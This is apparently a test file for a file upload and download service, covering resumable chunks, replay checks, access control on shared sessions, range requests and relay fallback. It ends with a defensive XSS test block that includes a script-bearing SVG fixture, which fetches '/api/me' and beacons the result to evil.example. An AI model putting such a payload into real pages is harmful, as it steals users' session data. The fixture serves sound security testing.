      uploadTotalSize: '5',
      uploadOriginalName: 'hello.txt',
      uploadLastModified: '1234',
    };
    const request = (body: string, offset: number) => {
      const form = new FormData();
      form.append('file', new File([body], 'hello.txt', { type: 'text/plain' }));
      form.append('clientUploadId', fields.clientUploadId);
      form.append('uploadOffset', String(offset));
      form.append('uploadTotalSize', fields.uploadTotalSize);
      form.append('uploadOriginalName', fields.uploadOriginalName);
      form.append('uploadLastModified', fields.uploadLastModified);
      return app.request('/api/server/srv-1/upload', {
        method: 'POST', headers: { Authorization: 'Bearer test' }, body: form,
      });
    };

    const first = await request('hel', 0);
    expect(first.status).toBe(200);
    await expect(first.json()).resolves.toEqual({ ok: true, complete: false, committedBytes: 3 });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();

    // Lost-response replay: the exact chunk is accepted without appending it.
    const duplicate = await request('hel', 0);
    await expect(duplicate.json()).resolves.toEqual({ ok: true, complete: false, committedBytes: 3 });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();

    const changed = await request('HEX', 0);
    expect(changed.status).toBe(400);
    await expect(changed.json()).resolves.toMatchObject({ error: 'upload_content_mismatch' });

    const finished = await request('lo', 3);
    expect(finished.status).toBe(200);
    await expect(finished.json()).resolves.toMatchObject({ ok: true, attachment: { daemonPath: '/tmp/resume.txt' } });
    expect(sendFileTransferRequestMock).toHaveBeenCalledOnce();
    expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).toEqual(expect.objectContaining({
      type: 'file.upload_fetch',
      clientUploadId: fields.clientUploadId,
      originalName: fields.uploadOriginalName,
      size: 5,
    }));
  });

  it('computes identical async SHA-256 digests on multi-chunk binary resumable uploads and replay validation', async () => {
    const app = makeApp();
    const partA = Buffer.alloc(128 * 1024, 0xab);
    const partB = Buffer.alloc(64 * 1024, 0xcd);
    const assembledExpected = Buffer.concat([partA, partB]);
    sendFileTransferRequestMock.mockImplementationOnce(async (_requestId, message) => {
      const uploadUrl = new URL((message as { downloadUrl: string }).downloadUrl);
      const staged = await app.request(`${uploadUrl.pathname}${uploadUrl.search}`);
      const stagedBuf = Buffer.from(await staged.arrayBuffer());
      expect(stagedBuf.equals(assembledExpected)).toBe(true);
      return {
        type: 'file.upload_done',
        attachment: {
          id: 'cccccccccccccccccccccccccccccccc.bin',
          source: 'upload',
          daemonPath: '/tmp/binary.bin',
          downloadable: true,
        },
      };
    });
    const clientUploadId = `resumable_${crypto.randomUUID().replaceAll('-', '')}`;
    const sendChunk = (bytes: Uint8Array, offset: number) => {
      const form = new FormData();
      form.append('file', new File([bytes], 'binary.bin', { type: 'application/octet-stream' }));
      form.append('clientUploadId', clientUploadId);
      form.append('uploadOffset', String(offset));
      form.append('uploadTotalSize', String(assembledExpected.length));
      form.append('uploadOriginalName', 'binary.bin');
      form.append('uploadLastModified', '5678');
      return app.request('/api/server/srv-1/upload', {
        method: 'POST', headers: { Authorization: 'Bearer test' }, body: form,
      });
    };

    const res1 = await sendChunk(partA, 0);
    expect(res1.status).toBe(200);
    await expect(res1.json()).resolves.toEqual({ ok: true, complete: false, committedBytes: partA.length });

    // Identical replay matches stored async SHA-256
    const replay = await sendChunk(partA, 0);
    expect(replay.status).toBe(200);
    await expect(replay.json()).resolves.toEqual({ ok: true, complete: false, committedBytes: partA.length });

    // Corrupted replay at same offset is rejected via async SHA-256 mismatch
    const tampered = Buffer.from(partA);
    tampered[0] ^= 0xff;
    const badReplay = await sendChunk(tampered, 0);
    expect(badReplay.status).toBe(400);
    await expect(badReplay.json()).resolves.toMatchObject({ error: 'upload_content_mismatch' });

    const res2 = await sendChunk(partB, partA.length);
    expect(res2.status).toBe(200);
    await expect(res2.json()).resolves.toMatchObject({ ok: true, attachment: { daemonPath: '/tmp/binary.bin' } });
  });

  it('omits clientUploadId when relaying to an older daemon without direct-transfer capability', async () => {
    hasDaemonCapabilityMock.mockImplementation((capability: string) => (
      capability === FILE_TRANSFER_UPLOAD_FETCH_CAPABILITY
    ));

    const form = new FormData();
    form.append('file', new File(['hello'], 'hello.txt', { type: 'text/plain' }));
    form.append('clientUploadId', 'client_upload_1234');

    const res = await makeApp().request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: form,
    });

    expect(res.status).toBe(200);
    expect(hasDaemonCapabilityMock).toHaveBeenCalledWith(DIRECT_FILE_TRANSFER_UPLOAD_RECOVERY_CAPABILITY);
    expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).toEqual(expect.objectContaining({
      type: FILE_TRANSFER_MSG.UPLOAD_FETCH,
    }));
    expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).not.toHaveProperty('clientUploadId');
  });

  it('cleans relay-staged uploads after a successful daemon fetch grace window', async () => {
    vi.useFakeTimers();
    try {
      const app = makeApp();
      sendFileTransferRequestMock.mockImplementationOnce(async (_requestId, message) => {
        const uploadMessage = message as { downloadUrl: string };
        const fetchUrl = new URL(uploadMessage.downloadUrl);
        const stagedPath = `${fetchUrl.pathname}${fetchUrl.search}`;

        const first = await app.request(stagedPath);
        expect(first.status).toBe(200);
        await expect(first.text()).resolves.toBe('hello');

        await vi.advanceTimersByTimeAsync(30_001);
        const expired = await app.request(stagedPath);
        expect(expired.status).toBe(404);

        return {
          type: 'file.upload_done',
          attachment: {
            id: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.txt',
            source: 'upload',
            daemonPath: '/tmp/upload.txt',
            downloadable: true,
          },
        };
      });

      const form = new FormData();
      form.append('file', new File(['hello'], 'hello.txt', { type: 'text/plain' }));

      const res = await app.request('/api/server/srv-1/upload', {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
        body: form,
      });

      expect(res.status).toBe(200);
    } finally {
      vi.useRealTimers();
    }
  });

  it('rechecks controlled access before a daemon redeems a staged upload', async () => {
    const app = makeApp();
    queryOneMock.mockResolvedValue({
      user_id: 'machine-owner', node_role: 'controlled', exec_enabled: true,
      revoked_at: null, access_role: 'participant', access_source: 'share', exec_granted: true,
    });
    let stagedStatus: number | undefined;
    sendFileTransferRequestMock.mockImplementationOnce(async (_requestId, message) => {
      const uploadUrl = new URL((message as { downloadUrl: string }).downloadUrl);
      queryOneMock.mockResolvedValue({
        user_id: 'machine-owner', node_role: 'controlled', exec_enabled: true,
        revoked_at: null, access_role: 'viewer', access_source: 'share', exec_granted: false,
      });
      invalidateMachineAdmissionCache(lastMockDb as never, { serverId: 'controlled-1', reason: 'share' });
      const staged = await app.request(`${uploadUrl.pathname}${uploadUrl.search}`);
      stagedStatus = staged.status;
      return { type: 'file.upload_error', message: 'forbidden' };
    });

    const form = new FormData();
    form.append('file', new File(['secret'], 'secret.txt', { type: 'text/plain' }));
    const response = await app.request('/api/server/controlled-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1' },
      body: form,
    });

    expect(response.status).toBe(403);
    expect(stagedStatus).toBe(403);
  });

  it('falls back to legacy base64 upload when daemon has no relay fetch capability', async () => {
    hasDaemonCapabilityMock.mockReturnValue(false);

    const form = new FormData();
    form.append('file', new File(['hello'], 'hello.txt', { type: 'text/plain' }));

    const res = await makeApp().request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: form,
    });

    expect(res.status).toBe(200);
    await expect(res.json()).resolves.toMatchObject({
      ok: true,
      attachment: {
        serverId: 'srv-1',
        daemonPath: '/tmp/upload.txt',
      },
    });
    expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).toEqual(expect.objectContaining({
      type: 'file.upload',
      originalName: 'hello.txt',
      mime: 'text/plain',
      size: 5,
      content: Buffer.from('hello').toString('base64'),
    }));
    expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).not.toHaveProperty('downloadUrl');
  });

  it('forwards authorized sessionName on POST /api/server/:id/upload to standard daemon frames', async () => {
    hasDaemonCapabilityMock.mockReturnValue(false);

    const form = new FormData();
    form.append('file', new File(['sample'], 'note.txt', { type: 'text/plain' }));

    const res = await makeApp().request('/api/server/srv-1/upload?sessionName=deck_session_a', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: form,
    });

    expect(res.status).toBe(200);
    expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).toEqual(expect.objectContaining({
      type: 'file.upload',
      sessionName: 'deck_session_a',
    }));
  });

  it('streams daemon fetch progress for browsers that opt in', async () => {
    sendFileTransferRequestMock.mockImplementationOnce(async (_requestId, _message, _timeoutMs, onProgress) => {
      onProgress?.({
        type: 'file.upload_progress',
        uploadId: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
        loaded: 3,
        total: 6,
      });
      return {
        type: 'file.upload_done',
        attachment: {
          id: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.txt',
          source: 'upload',
          daemonPath: '/tmp/upload.txt',
          downloadable: true,
        },
      };
    });

    const form = new FormData();
    form.append('file', new File(['hello!'], 'hello.txt', { type: 'text/plain' }));

    const res = await makeApp().request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: {
        Authorization: 'Bearer test',
        Accept: 'application/x-ndjson',
      },
      body: form,
    });

    expect(res.status).toBe(200);
    expect(res.headers.get('content-type')).toContain('application/x-ndjson');
    const lines = (await res.text()).trim().split('\n').map((line) => JSON.parse(line));
    expect(lines).toEqual([
      expect.objectContaining({ type: 'file.upload_progress', loaded: 0, total: 6 }),
      expect.objectContaining({ type: 'file.upload_progress', loaded: 3, total: 6 }),
      expect.objectContaining({
        type: 'file.upload_done',
        ok: true,
        attachment: expect.objectContaining({
          serverId: 'srv-1',
          daemonPath: '/tmp/upload.txt',
        }),
      }),
    ]);
  });

  it('drops daemon progress that arrives after the client cancels the stream', async () => {
    let onProgress: ((payload: Record<string, unknown>) => void) | undefined;
    let resolveDaemon!: (result: unknown) => void;
    sendFileTransferRequestMock.mockImplementationOnce(async (_requestId, _message, _timeoutMs, progress) => {
      onProgress = progress;
      return new Promise((resolve) => {
        resolveDaemon = resolve;
      });
    });

    const form = new FormData();
    form.append('file', new File(['hello!'], 'hello.txt', { type: 'text/plain' }));
    const response = await makeApp().request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: {
        Authorization: 'Bearer test',
        Accept: 'application/x-ndjson',
      },
      body: form,
    });

    const reader = response.body!.getReader();
    await expect(reader.read()).resolves.toMatchObject({ done: false });
    await reader.cancel();

    expect(() => onProgress?.({
      type: 'file.upload_progress',
      uploadId: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
      loaded: 3,
      total: 6,
    })).not.toThrow();

    resolveDaemon({
      type: 'file.upload_done',
      attachment: {
        id: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.txt',
        source: 'upload',
        daemonPath: '/tmp/upload.txt',
        downloadable: true,
      },
    });
    await Promise.resolve();
    await Promise.resolve();
  });
});

describe('file-transfer attachment deletion route', () => {
  beforeEach(() => {
    sendFileTransferRequestMock.mockReset();
    isDaemonConnectedMock.mockReset().mockReturnValue(true);
    hasDaemonCapabilityMock.mockReset().mockReturnValue(true);
    daemonConnectionGenerationMock.mockReset().mockReturnValue(1);
    mockResolveServerMemberAccessOrShareDeny.mockReset().mockResolvedValue({ ok: true, role: 'owner' });
    mockResolveHttpShareAccessForCoveredSession.mockReset();
    queryOneMock.mockReset().mockResolvedValue({ user_id: 'user-1', node_role: 'full', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    sendFileTransferRequestMock.mockResolvedValue({ type: FILE_TRANSFER_MSG.DELETE_DONE, requestId: 'a'.repeat(32) });
  });

  it('authorizes the member and relays an exact attachment delete request', async () => {
    const response = await makeApp().request('/api/server/srv-1/uploads/abcdef1234.txt', {
      method: 'DELETE',
      headers: { Authorization: 'Bearer test' },
    });

    expect(response.status).toBe(200);
    await expect(response.json()).resolves.toEqual({ ok: true });
    expect(mockResolveServerMemberAccessOrShareDeny).toHaveBeenCalledWith(expect.anything(), {
      serverId: 'srv-1',
      userId: 'user-1',
    });
    expect(sendFileTransferRequestMock).toHaveBeenCalledWith(
      'a'.repeat(32),
      { type: FILE_TRANSFER_MSG.DELETE, requestId: 'a'.repeat(32), attachmentId: 'abcdef1234.txt' },
      30_000,
      undefined,
      undefined,
    );
  });

  it('rejects share-only attachment deletion before contacting the daemon', async () => {
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValueOnce({
      ok: false,
      reason: 'share-direct-surface-denied',
    });

    const response = await makeApp().request('/api/server/srv-1/uploads/abcdef1234.txt', {
      method: 'DELETE',
      headers: { Authorization: 'Bearer test' },
    });

    expect(response.status).toBe(403);
    await expect(response.json()).resolves.toEqual({
      error: 'forbidden',
      reason: 'share-direct-surface-denied',
    });
    expect(mockResolveServerMemberAccessOrShareDeny).toHaveBeenCalledOnce();
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('allows a shared participant to delete an uploaded attachment in the covered session', async () => {
    mockSharedFileAccess('participant');
    const response = await makeApp().request(
      '/api/server/srv-1/uploads/abcdef1234.txt?sessionName=deck_project_brain',
      { method: 'DELETE', headers: { Authorization: 'Bearer test' } },
    );

    expect(response.status).toBe(200);
    expect(sendFileTransferRequestMock).toHaveBeenCalledWith(
      'a'.repeat(32),
      expect.objectContaining({ type: FILE_TRANSFER_MSG.DELETE, attachmentId: 'abcdef1234.txt' }),
      30_000,
      undefined,
      undefined,
    );
  });

  it('rejects malformed attachment ids before contacting the daemon', async () => {
    const response = await makeApp().request('/api/server/srv-1/uploads/not.valid.ext.more', {
      method: 'DELETE',
      headers: { Authorization: 'Bearer test' },
    });
    expect(response.status).toBe(400);
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });
});

describe('file-transfer download route', () => {
  beforeEach(() => {
    sendFileTransferRequestMock.mockReset();
    isDaemonConnectedMock.mockReset();
    hasDaemonCapabilityMock.mockReset();
    daemonConnectionGenerationMock.mockReset().mockReturnValue(1);
    isDaemonConnectedMock.mockReturnValue(true);
    hasDaemonCapabilityMock.mockReturnValue(true);
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: true, role: 'owner' });
    mockResolveHttpShareAccess.mockReset().mockResolvedValue({
      membership: 'none',
      actor: { kind: 'none', effectiveActorRole: null, coverage: null },
    });
    mockResolveHttpShareAccessForCoveredSession.mockReset();
    queryOneMock.mockReset().mockImplementation(async (sql: string) => {
      if (sql.includes('FROM users')) {
        return { id: 'user-1', status: 'active' };
      }
      return {
        user_id: 'user-1', node_role: 'full', exec_enabled: true,
        revoked_at: null, access_role: 'owner',
      };
    });
  });

  it('allows a shared viewer to download and preview a covered-session attachment', async () => {
    mockSharedFileAccess('viewer');
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.DOWNLOAD_DONE,
      content: Buffer.from('shared image bytes').toString('base64'),
      mime: 'image/png',
      filename: 'shared.png',
    });

    const response = await makeApp().request(
      '/api/server/srv-1/uploads/abc123/download?sessionName=deck_project_brain',
      { headers: { Authorization: 'Bearer test' } },
    );

    expect(response.status).toBe(200);
    expect(response.headers.get('content-type')).toContain('image/png');
    expect(response.headers.get('content-disposition')).toContain('inline');
    await expect(response.text()).resolves.toBe('shared image bytes');
    expect(mockResolveHttpShareAccessForCoveredSession).toHaveBeenCalledWith(expect.anything(), expect.objectContaining({
      target: { kind: 'main', serverId: 'srv-1', sessionName: 'deck_project_brain' },
    }));
  });

  it('gives owners and whole-server share participants global download and unpinned download-token access', async () => {
    mockResolveHttpShareAccess.mockReset();
    mockResolveHttpShareAccess.mockResolvedValue({
      membership: 'none',
      actor: {
        kind: 'share',
        effectiveActorRole: 'participant',
        coverage: { target: { kind: 'server', serverId: 'srv-1' } },
      },
    });
    const app = makeApp();
    sendFileTransferRequestMock.mockResolvedValue({
      type: FILE_TRANSFER_MSG.DOWNLOAD_DONE,
      content: Buffer.from('global bytes').toString('base64'),
      mime: 'text/plain',
      filename: 'global.txt',
    });

    // 1) Owner minting download-token with a sessionName query param stays global (never pins token to tab).
    const ownerTokenRes = await app.request(
      '/api/server/srv-1/uploads/abc123/download-token?sessionName=deck_session_a',
      { method: 'POST', headers: { Authorization: 'Bearer test' } },
    );
    expect(ownerTokenRes.status).toBe(200);
    const { token: ownerToken } = await ownerTokenRes.json() as { token: string };
    const ownerRedeemRes = await app.request(
      `/api/server/srv-1/uploads/abc123/download?token=${ownerToken}&sessionName=deck_session_b`,
    );
    expect(ownerRedeemRes.status).toBe(200);
    expect(await ownerRedeemRes.text()).toBe('global bytes');
    expect(mockResolveHttpShareAccessForCoveredSession).not.toHaveBeenCalled();

    // 2) Whole-server share participant downloads globally without or across sessionName values.
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({
      ok: false,
      reason: 'share-direct-surface-denied',
    });
    const serverTokenRes = await app.request(
      '/api/server/srv-1/uploads/abc123/download-token?sessionName=deck_session_a',
      { method: 'POST', headers: { Authorization: 'Bearer test' } },
    );
    expect(serverTokenRes.status).toBe(200);
    const { token: serverToken } = await serverTokenRes.json() as { token: string };
    const serverRedeemRes = await app.request(
      `/api/server/srv-1/uploads/abc123/download?token=${serverToken}`,
    );
    expect(serverRedeemRes.status).toBe(200);
    expect(await serverRedeemRes.text()).toBe('global bytes');

    const serverDirectRes = await app.request(
      '/api/server/srv-1/uploads/abc123/download',
      { headers: { Authorization: 'Bearer test' } },
    );
    expect(serverDirectRes.status).toBe(200);
    expect(await serverDirectRes.text()).toBe('global bytes');
    expect(mockResolveHttpShareAccessForCoveredSession).not.toHaveBeenCalled();
  });

  it('keeps tab-level share downloads and download-tokens strictly scoped to their shared session', async () => {
    mockResolveHttpShareAccess.mockReset().mockResolvedValue({
      membership: 'none',
      actor: { kind: 'none', effectiveActorRole: null, coverage: null },
    });
    mockSharedFileAccess('viewer');
    const app = makeApp();
    sendFileTransferRequestMock.mockResolvedValue({
      type: FILE_TRANSFER_MSG.DOWNLOAD_DONE,
      content: Buffer.from('tab bytes').toString('base64'),
      mime: 'text/plain',
      filename: 'tab.txt',
    });

    // Without sessionName, tab-level share is denied.
    const noSessionRes = await app.request(
      '/api/server/srv-1/uploads/abc123/download',
      { headers: { Authorization: 'Bearer test' } },
    );
    expect(noSessionRes.status).toBe(403);

    // Minting a download-token binds it to deck_project_brain even if redeemed later with a different sessionName query.
    const tabTokenRes = await app.request(
      '/api/server/srv-1/uploads/abc123/download-token?sessionName=deck_project_brain',
      { method: 'POST', headers: { Authorization: 'Bearer test' } },
    );
    expect(tabTokenRes.status).toBe(200);
    const { token: tabToken } = await tabTokenRes.json() as { token: string };
    const tabRedeemRes = await app.request(
      `/api/server/srv-1/uploads/abc123/download?token=${tabToken}&sessionName=deck_other_session`,
    );
    expect(tabRedeemRes.status).toBe(200);
    expect(mockResolveHttpShareAccessForCoveredSession).toHaveBeenLastCalledWith(
      expect.anything(),
      expect.objectContaining({
        target: { kind: 'main', serverId: 'srv-1', sessionName: 'deck_project_brain' },
      }),
    );
  });

  it('uses canonical SERVER_URL for the controlled-node staged upload callback', async () => {
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: 'file.download_done',
      content: Buffer.from('hello').toString('base64'),
      mime: 'text/plain',
      filename: 'hello.txt',
    });

    const response = await makeApp('https://im.codes').request(
      'http://internal-pod:3000/api/server/srv-1/uploads/abc123/download',
      { headers: { Authorization: 'Bearer test' } },
    );

    expect(response.status).toBe(200);
    const message = sendFileTransferRequestMock.mock.calls[0]?.[1] as { uploadUrl: string };
    expect(new URL(message.uploadUrl).origin).toBe('https://im.codes');
  });

  it('starts the browser download when the daemon PUT starts even if bridge ready never resolves', async () => {
    const app = makeApp();
    let stagedPut: Promise<Response> | undefined;

    sendFileTransferRequestMock.mockImplementationOnce((_requestId, message) => {
      const downloadMessage = message as { type: string; uploadUrl: string };
      expect(downloadMessage.type).toBe(FILE_TRANSFER_MSG.DOWNLOAD_STREAM);
      const uploadUrl = new URL(downloadMessage.uploadUrl);
      stagedPut = app.request(`${uploadUrl.pathname}${uploadUrl.search}`, {
        method: 'PUT',
        headers: {
          'Content-Type': 'text/plain',
          'Content-Length': '5',
          'x-imcodes-filename': encodeURIComponent('hello.txt'),
        },
        body: 'hello',
      });
      return new Promise(() => {});
    });

    const res = await app.request('/api/server/srv-1/uploads/abc123/download', {
      headers: { Authorization: 'Bearer test' },
    });

    expect(res.status).toBe(200);
    expect(res.headers.get('content-type')).toContain('text/plain');
    expect(res.headers.get('content-length')).toBe('5');
    expect(res.headers.get('content-disposition')).toContain('hello.txt');
    await expect(res.text()).resolves.toBe('hello');
    await expect(stagedPut).resolves.toMatchObject({ status: 200 });
    expect(sendFileTransferRequestMock).toHaveBeenCalledWith(
      expect.any(String),
      expect.objectContaining({
        type: FILE_TRANSFER_MSG.DOWNLOAD_STREAM,
        attachmentId: 'abc123',
        uploadUrl: expect.stringContaining('/api/server/srv-1/download-staged/'),
      }),
      FILE_TRANSFER_LIMITS.DOWNLOAD_TIMEOUT_MS,
    );
    expect(hasDaemonCapabilityMock).toHaveBeenCalledWith(FILE_TRANSFER_DOWNLOAD_STREAM_CAPABILITY);
  });

  it('resumes an interrupted download from the byte the browser asks for', async () => {
    const app = makeApp();
    let stagedPut: Promise<Response> | undefined;
    sendFileTransferRequestMock.mockImplementationOnce((_requestId, message) => {
      const downloadMessage = message as { type: string; uploadUrl: string; offset?: number };
      expect(downloadMessage).toMatchObject({ type: FILE_TRANSFER_MSG.DOWNLOAD_STREAM, offset: 2 });
      const uploadUrl = new URL(downloadMessage.uploadUrl);
      // The node streams only the missing tail and says where it starts.
      stagedPut = app.request(`${uploadUrl.pathname}${uploadUrl.search}`, {
        method: 'PUT',
        headers: {
          'Content-Type': 'text/plain',
          'Content-Length': '3',
          [FILE_TRANSFER_RELAY_HEADER.FILENAME]: encodeURIComponent('hello.txt'),
          [FILE_TRANSFER_RELAY_HEADER.OFFSET]: '2',
        },
        body: 'llo',
      });
      return new Promise(() => {});
    });

    const res = await app.request('/api/server/srv-1/uploads/abc123/download', {
      headers: { Authorization: 'Bearer test', Range: formatFileTransferRangeRequest(2) },
    });

    expect(res.status).toBe(206);
    expect(res.headers.get('content-range')).toBe('bytes 2-4/5');
    expect(res.headers.get('content-length')).toBe('3');
    expect(res.headers.get('accept-ranges')).toBe('bytes');
    await expect(res.text()).resolves.toBe('llo');
    await expect(stagedPut).resolves.toMatchObject({ status: 200 });
  });

  it('serves the missing tail of a small inline download, and 416 past its end', async () => {
    sendFileTransferRequestMock.mockResolvedValue({
      type: 'file.download_done',
      content: Buffer.from('hello').toString('base64'),
      mime: 'text/plain',
      filename: 'hello.txt',
    });
    const app = makeApp();
    const tail = await app.request('/api/server/srv-1/uploads/abc123/download', {
      headers: { Authorization: 'Bearer test', Range: formatFileTransferRangeRequest(3) },
    });
    expect(tail.status).toBe(206);
    expect(tail.headers.get('content-range')).toBe('bytes 3-4/5');
    await expect(tail.text()).resolves.toBe('lo');

    const past = await app.request('/api/server/srv-1/uploads/abc123/download', {
      headers: { Authorization: 'Bearer test', Range: formatFileTransferRangeRequest(5) },
    });
    expect(past.status).toBe(416);
    expect(past.headers.get('content-range')).toBe('bytes */5');
  });

  it('rejects a staged download sink when controlled access was revoked after minting', async () => {
    const app = makeApp();
    queryOneMock.mockResolvedValue({
      user_id: 'machine-owner', node_role: 'controlled', exec_enabled: true,
      revoked_at: null, access_role: 'participant', access_source: 'share', exec_granted: true,
    });
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.PATH_HANDLE_DONE,
      attachment: { id: 'abc123', source: 'local', downloadable: true },
      sourceIdentity: { size: 6, mtimeMs: 1, device: 2, inode: 3 },
    });
    expect((await app.request('/api/server/controlled-1/machine-file-handle', {
      method: 'POST', headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1' },
      body: JSON.stringify({ path: '/scoped/secret.txt' }),
    })).status).toBe(200);
    const stagedStatuses: number[] = [];
    sendFileTransferRequestMock.mockImplementation(async (_requestId, message) => {
      if ((message as { type?: string }).type !== FILE_TRANSFER_MSG.DOWNLOAD_STREAM) {
        return { type: 'file.download_error', message: 'not_found' };
      }
      const uploadUrl = new URL((message as { uploadUrl: string }).uploadUrl);
      queryOneMock.mockResolvedValue(null);
      const staged = await app.request(`${uploadUrl.pathname}${uploadUrl.search}`, {
        method: 'PUT',
        headers: { 'Content-Type': 'text/plain', 'Content-Length': '6' },
        body: 'secret',
      });
      stagedStatuses.push(staged.status);
      return { type: 'file.download_error', message: 'not_found' };
    });

    const response = await app.request('/api/server/controlled-1/uploads/abc123/download', {
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1' },
    });

    expect(response.status).toBe(403);
    expect(stagedStatuses.length).toBeGreaterThan(0);
    expect(stagedStatuses.every((status) => status === 403)).toBe(true);
  });

  it('falls back to the base64 download when the streamed relay fails to deliver bytes', async () => {
    const app = makeApp();
    // Every relay attempt rejects (relay wedged / never delivers); the base64
    // file.download fallback then succeeds.
    sendFileTransferRequestMock.mockImplementation((_requestId: string, message: unknown) => {
      const type = (message as { type: string }).type;
      if (type === FILE_TRANSFER_MSG.DOWNLOAD_STREAM) return Promise.reject(new Error('relay_upload_502'));
      expect(type).toBe('file.download');
      return Promise.resolve({
        content: Buffer.from('hello world').toString('base64'),
        mime: 'text/plain',
        filename: 'hello.txt',
      });
    });

    const res = await app.request('/api/server/srv-1/uploads/abc123/download', {
      headers: { Authorization: 'Bearer test' },
    });

    expect(res.status).toBe(200);
    expect(res.headers.get('content-type')).toContain('text/plain');
    expect(res.headers.get('content-disposition')).toContain('hello.txt');
    await expect(res.text()).resolves.toBe('hello world');
    // All relay retries + the base64 fallback were issued.
    expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(FILE_TRANSFER_LIMITS.DOWNLOAD_STREAM_MAX_ATTEMPTS + 1);
  });

  it('surfaces a genuine not_found from the relay without a pointless base64 retry', async () => {
    const app = makeApp();
    sendFileTransferRequestMock.mockImplementationOnce((_requestId: string, message: unknown) => {
      expect((message as { type: string }).type).toBe(FILE_TRANSFER_MSG.DOWNLOAD_STREAM);
      return Promise.resolve({ type: 'file.download_error', message: 'not_found' });
    });

    const res = await app.request('/api/server/srv-1/uploads/abc123/download', {
      headers: { Authorization: 'Bearer test' },
    });

    expect(res.status).toBe(404);
    // A genuine missing-handle error must NOT trigger a base64 fallback.
    expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(1);
  });

  it('falls back to base64 when the relay reports a transport error (not a missing handle)', async () => {
    const app = makeApp();
    // Every relay attempt returns a transport error (NOT not_found); the base64
    // file.download fallback then succeeds.
    sendFileTransferRequestMock.mockImplementation((_requestId: string, message: unknown) => {
      const type = (message as { type: string }).type;
      if (type === FILE_TRANSFER_MSG.DOWNLOAD_STREAM) return Promise.resolve({ type: 'file.download_error', message: 'relay_upload_502' });
      expect(type).toBe('file.download');
      return Promise.resolve({
        content: Buffer.from('recovered').toString('base64'),
        mime: 'text/plain',
        filename: 'r.txt',
      });
    });

    const res = await app.request('/api/server/srv-1/uploads/abc123/download', {
      headers: { Authorization: 'Bearer test' },
    });

    expect(res.status).toBe(200);
    await expect(res.text()).resolves.toBe('recovered');
    // Relay errors → retries → base64 fallback, instead of a hard failure.
    expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(FILE_TRANSFER_LIMITS.DOWNLOAD_STREAM_MAX_ATTEMPTS + 1);
  });

  it('returns a small file INLINE (file.download_done over WS) in one round-trip — no relay PUT, no fallback', async () => {
    const app = makeApp();
    // The daemon returns small files inline over the WS RPC instead of streaming
    // through the relay. The server must return those bytes directly — the fast
    // path that makes tiny files instant instead of waiting on the relay.
    sendFileTransferRequestMock.mockImplementationOnce((_requestId: string, message: unknown) => {
      expect((message as { type: string }).type).toBe(FILE_TRANSFER_MSG.DOWNLOAD_STREAM);
      return Promise.resolve({
        type: 'file.download_done',
        content: Buffer.from('hi there').toString('base64'),
        mime: 'text/plain',
        filename: 'note.txt',
      });
    });

    const res = await app.request('/api/server/srv-1/uploads/abc123/download', {
      headers: { Authorization: 'Bearer test' },
    });

    expect(res.status).toBe(200);
    expect(res.headers.get('content-type')).toContain('text/plain');
    expect(res.headers.get('content-disposition')).toContain('note.txt');
    await expect(res.text()).resolves.toBe('hi there');
    // Exactly one WS call: no relay PUT and no base64 fallback round-trip.
    expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(1);
  });
});

/**
 * Owner decision (audit tsk_854675e1e2, Q5iii): the download routes answer on the app origin, so a script-bearing SVG / HTML file
 * served inline would run there (stored XSS against whoever opens the link). Only raster images are inline; every response carries
 * nosniff and a sandboxing CSP. Both serving paths (inline base64 and the streaming relay) are exercised with the real route.
 */
describe('file-transfer download route: nothing renders as a document on the app origin', () => {
  const SCRIPT_SVG = '<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("/api/me").then(r=>r.text()).then(t=>navigator.sendBeacon("https://evil.example/",t))</script><foreignObject><iframe srcdoc="<script>alert(1)</script>"></iframe></foreignObject></svg>';
  const SCRIPT_HTML = '<!doctype html><script>alert(document.domain)</script>';

  beforeEach(() => {
    sendFileTransferRequestMock.mockReset();
    isDaemonConnectedMock.mockReset().mockReturnValue(true);
    hasDaemonCapabilityMock.mockReset().mockReturnValue(true);
    daemonConnectionGenerationMock.mockReset().mockReturnValue(1);
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: true, role: 'owner' });
    queryOneMock.mockReset().mockResolvedValue({ user_id: 'user-1', node_role: 'full', exec_enabled: true, revoked_at: null, access_role: 'owner' });
  });

  async function downloadInline(mime: string | undefined, filename: string, body: string) {
    sendFileTransferRequestMock.mockResolvedValueOnce({
